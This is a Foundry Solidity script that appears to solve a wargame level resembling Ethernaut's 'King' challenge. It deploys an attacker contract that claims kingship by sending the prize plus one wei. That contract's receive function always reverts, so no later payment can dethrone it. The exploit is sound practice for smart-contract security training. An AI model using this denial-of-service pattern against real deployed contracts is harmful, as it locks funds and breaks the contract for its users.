// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

// TODO: Define the target contract interface
interface ITarget {
    // Add interface methods here
    function _king() external view returns (address);
     function prize() external view returns (uint256);
}

contract LastKing {
    // Constructor to receive ETH when deployed
    constructor() payable {}

    // Function to claim kingship by sending ETH to target
    function claimKing(address target) external {
        (bool success, ) = target.call{value: address(this).balance}("");
        require(success, "Failed to claim king");
    }
    
    receive() external payable {
        // Reject any incoming ETH transfers
        revert("I refuse to be king!");
    }

}
    
contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        ITarget target = ITarget(INSTANCE);

       uint256 currentPrize = target.prize();
       uint256 amount = currentPrize + 1;


        // Deploy LastKing with enough ETH to claim kingship
        LastKing lastKing = new LastKing{value: amount}();

        console2.log("Attacker contract deployed at:", address(lastKing));

        // Claim kingship by sending ETH to target
        lastKing.claimKing(INSTANCE);
        
        address king = target._king();
        console2.log("New king is:", king);

        tearDownBase();
    }
}
